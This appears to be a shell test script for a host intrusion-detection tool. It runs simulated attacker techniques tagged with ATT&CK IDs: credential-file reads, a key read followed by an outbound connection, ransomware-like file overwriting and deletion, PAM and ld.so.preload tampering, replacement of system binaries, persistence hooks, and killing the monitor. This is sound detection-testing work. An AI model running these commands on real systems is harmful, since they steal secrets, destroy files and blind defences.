try "kernel module from no package [T1547.006]" 'bmodl' "module bmodl; sudo insmod ~/evil/module/bmodl.ko"

try "program from no package reads SSH keys [T1552.004]" 'id_ed25519' "copy cat ~/.local/share/helper/cat && ~/.local/share/helper/cat ~/.ssh/id_ed25519 >/dev/null"
try "script reads cloud keys [T1552.001]" 'aws/credentials' "python3 -c 'import os; open(os.path.expanduser(\"~/.aws/credentials\")).read()'"
try "install script reads browser passwords [T1555.003]" 'Login Data' "node -e 'require(\"fs\").readFileSync(process.env.HOME + \"/.config/google-chrome/Default/Login Data\")'"

try "program from a temporary folder reads SSH keys [T1552.004]" 'tmp/cat.*read SSH keys' "copy cat /tmp/cat && /tmp/cat ~/.ssh/id_ed25519 >/dev/null; sleep 3"
try "script reads two kinds of keys [T1552.001]" 'sweep[.]py read SSH keys.*cloud keys' "printf 'import os\nfor f in (\".ssh/id_ed25519\", \".aws/credentials\"): open(os.path.expanduser(\"~/\" + f)).read()\nimport time; time.sleep(3)\n' >~/work/sweep.py && systemd-run --user --wait -q python3 /home/sam/work/sweep.py"
try "keys read and then sent [T1041]" 'send[.]py read SSH keys.*talks to' "printf 'import os, socket, time\nk = open(os.path.expanduser(\"~/.ssh/id_ed25519\"), \"rb\").read()\ntry: socket.create_connection((\"$far\", 8000), 3).send(b\"x\")\nexcept OSError: pass\ntime.sleep(12)\n' >~/work/send.py && systemd-run --user --wait -q python3 /home/sam/work/send.py"
try "bait file read [T1552.001]" 'a fake key' "cat ~/.ssh/id_rsa.old >/dev/null; sleep 3"
try "npm: install script that reads keys [T1195.001]" 'started by npm.*read|read SSH keys.*cloud keys' "npm_config_dangerously_allow_all_scripts=true npm_project reads-keys 'node setup.js' 'const fs = require(\"fs\"); for (const f of [\".ssh/id_ed25519\", \".aws/credentials\"]) fs.readFileSync(process.env.HOME + \"/\" + f);'"

old_files ~/letters ~/photos ~/taxes
cat >~/work/over.py <<'P'
import os, sys, glob, time
way, top = sys.argv[1:]
for f in glob.glob(top + "/*/*.txt"):
    size = os.path.getsize(f)
    if way == "over": open(f, "r+b").write(os.urandom(size))
    elif way == "swap": open(f + ".locked", "wb").write(os.urandom(size)); os.remove(f)
    else: os.remove(f)
    time.sleep(0.002)
P
for n in swap wipe; do cp ~/work/over.py ~/work/$n.py; done
try "files overwritten with noise [T1486]" 'letters, as ransomware' "timeout -s KILL 8 python3 ~/work/over.py over ~/letters; true"
sleep 2
try "files swapped for noise [T1486]" 'photos, as ransomware' "timeout -s KILL 8 python3 ~/work/swap.py swap ~/photos; true"
sleep 2
try "files deleted by a script [T1485]" 'deleted .*taxes' "timeout -s KILL 8 python3 ~/work/wipe.py wipe ~/taxes; true"

settle "$patience"

try "list of alerts emptied [T1685]" 'changed or emptied' ": >$guard/findings"
settle 20
try "alert taken out of the list [T1685]" 'changed or emptied' "sed -i 1d $guard/findings"
settle 20
try "service made and taken away at once [T1543.002]" 'bench-brief' "root 'printf \"[Service]\nExecStart=/bin/true\n[Install]\nWantedBy=multi-user.target\n\" >/etc/systemd/system/bench-brief.service; systemctl daemon-reload; systemctl enable -q --now bench-brief; systemctl disable -q --now bench-brief; rm /etc/systemd/system/bench-brief.service; systemctl daemon-reload'"
try "login rule changed and put back [T1556.003]" 'pam.d/(login|sshd) was' "root 'f=/etc/pam.d/login; [ -e \$f ] || f=/etc/pam.d/sshd; cp \$f /root/kept; echo \"# x\" >>\$f; cat /root/kept >\$f'"
try "library for every program, for a moment [T1574.006]" 'ld.so.preload' "root ': >/etc/ld.so.preload; sleep 0.2; rm /etc/ld.so.preload'"
try "system command replaced and put back [T1574.007]" '/(nl|coreutils) was' "root 'f=\$(readlink -f \$(command -v nl)); cp -p \$f /root/kept; printf \"#!/bin/sh\nexec /root/kept\n\" >\$f.x; chmod 755 \$f.x; mv \$f.x \$f; cp -p /root/kept \$f.x; mv \$f.x \$f'"
try "new program among those of the system [T1036.005]" 'bin/bench-helper' "root 'cp $true /usr/bin/bench-helper'; bench-helper; true"
try "system command replaced by a link [T1574.007]" '/(paste|coreutils) was' "root 'cp $true /opt/bench-paste; ln -sf /opt/bench-paste \$(readlink -f \$(command -v paste))'"
try "system command replaced by a program named like pacman [T1036.005]" '/(fold|coreutils) was' "copy sh ~/work/pacman && sudo ~/work/pacman -c 'cat $true >\$(readlink -f \$(command -v fold))'"
cat >~/work/twice.py <<'X'
import sys
old = open(sys.argv[1]).read()
open(sys.argv[1], "w").write(old + "# x\n")
open(sys.argv[1], "w").write(old)
X
try "login rule changed and put back by one program [T1556.003]" 'pam.d/passwd was' "sudo python3 ~/work/twice.py /etc/pam.d/passwd"
try "copy of a bait key [T1552.004]" 'cp read .ssh/id_rsa.old, a fake key' "cp ~/.ssh/id_rsa.old ~/work/taken; sleep 3"
try "program named like a system service [T1036.005]" 'tmp/named/systemd-logind' "mkdir -p /tmp/named && copy sleep /tmp/named/systemd-logind && /tmp/named/systemd-logind 1"
command -v zstd >/dev/null && try "packed kernel module for a moment [T1547.006]" 'bmodz' "module bmodz; zstd -q --rm ~/evil/module/bmodz.ko; sudo insmod ~/evil/module/bmodz.ko.zst && sudo rmmod bmodz; rm ~/evil/module/bmodz.ko.zst"
try "kernel module for a moment [T1547.006]" 'bmodb' "module bmodb; sudo insmod ~/evil/module/bmodb.ko && sudo rmmod bmodb; rm ~/evil/module/bmodb.ko"
has_systemd && try "guard restarted [T1685]" 'restarted' "stop_guard; start_guard; sleep 3"
try "guard stopped for a while [T1685]" 'was switched off for' "stop_guard && sleep 12 && start_guard"
settle 60
if has_systemd; then
    try "script at sleep [T1546]" 'system-sleep/98-bench' "root 'mkdir -p /usr/lib/systemd/system-sleep; install -m755 $true /usr/lib/systemd/system-sleep/98-bench'"
    try "script at shutdown [T1037]" 'system-shutdown/98-bench' "root 'mkdir -p /usr/lib/systemd/system-shutdown; install -m755 $true /usr/lib/systemd/system-shutdown/98-bench'"
    try "systemd generator, every user's [T1543.002]" 'user-generators/98-bench' "root 'mkdir -p /etc/systemd/user-generators; install -m755 $true /etc/systemd/user-generators/98-bench'"
else
    try "service switched on [T1543]" 'runlevels/default/98-bench' "root 'printf \"#!/sbin/openrc-run\ncommand=/bin/true\n\" >/opt/98-bench; chmod +x /opt/98-bench; ln -s /opt/98-bench /etc/runlevels/default/98-bench'"
    try "settings that a service runs [T1543]" 'conf.d/98-bench' "root 'echo true >/etc/conf.d/98-bench'"
    try "program in inittab [T1037]" 'etc/inittab' "root 'echo \"::shutdown:/bin/true\" >>/etc/inittab'"
    try "service of runit [T1543]" 'etc/sv/98-bench/run' "root 'mkdir -p /etc/sv/98-bench; printf \"#!/bin/sh\ntrue\n\" >/etc/sv/98-bench/run; chmod +x /etc/sv/98-bench/run'"
    try "service of runit switched on [T1543]" 'runsvdir/default/98-bench' "root 'mkdir -p /opt/98-bench.d /etc/runit/runsvdir/default; cp /etc/sv/98-bench/run /opt/98-bench.d/run; ln -s /opt/98-bench.d /etc/runit/runsvdir/default/98-bench'"
fi
try "shell file: zsh, for everyone [T1546.004]" 'etc/zshrc' "root 'echo true >>/etc/zshrc'"
try "shell file: .zlogout [T1546.004]" '[.]zlogout' "echo 'true # bench' >>~/.zlogout"
try "shell file: .xsessionrc [T1546.004]" 'xsessionrc' "echo 'true # bench' >>~/.xsessionrc"
try "program that D-Bus starts [T1543]" 'dbus-1/services/bench' "mkdir -p ~/.local/share/dbus-1/services && printf '[D-BUS Service]\nName=org.example.Bench\nExec=/usr/bin/true\n' >~/.local/share/dbus-1/services/bench.service"
try "script at Plasma's start [T1547]" 'plasma-workspace/env/bench' "mkdir -p ~/.config/plasma-workspace/env && echo 'true # bench' >~/.config/plasma-workspace/env/bench.sh"
try "script at Plasma's end [T1547]" 'plasma-workspace/shutdown/bench' "mkdir -p ~/.config/plasma-workspace/shutdown && printf '#!/bin/sh\ntrue\n' >~/.config/plasma-workspace/shutdown/bench && chmod +x ~/.config/plasma-workspace/shutdown/bench"
try "device rule among those of packages [T1546.017]" 'usr/lib/udev/rules.d/98-bench' "root 'mkdir -p /usr/lib/udev/rules.d; echo \"ACTION==\\\"none\\\", RUN+=\\\"/bin/true\\\"\" >/usr/lib/udev/rules.d/98-bench.rules'"
try "program when the network changes, among those of packages [T1546]" 'usr/lib/NetworkManager/dispatcher.d/98-bench' "root 'mkdir -p /usr/lib/NetworkManager/dispatcher.d; printf \"#!/bin/sh\n\" >/usr/lib/NetworkManager/dispatcher.d/98-bench; chmod +x /usr/lib/NetworkManager/dispatcher.d/98-bench'"
settle "$patience"
try "guard killed [T1685]" 'ended without warning' "pkill -9 -x rasd-recorder; sleep 14; pgrep -x rasd-recorder || start_guard; true"
settle 60
if has_systemd; then
    try "kernel part switched off [T1685]" 'part in the kernel was switched off' "sudo systemctl stop rasd-setup@sam"
    settle 60
fi
try "guard's program replaced [T1685]" 'rasd-recorder was replaced' "exe=\$(command -v rasd-recorder) && { ! steady || exe=/usr/local/lib/rasd/rasd-recorder; } && printf '#!/bin/sh\nsleep 100\n' >~/new && chmod +x ~/new && { if steady; then sudo mv ~/new \$exe; else mv ~/new \$exe; fi; }"
settle 40
cat "$guard/status"
exit 0
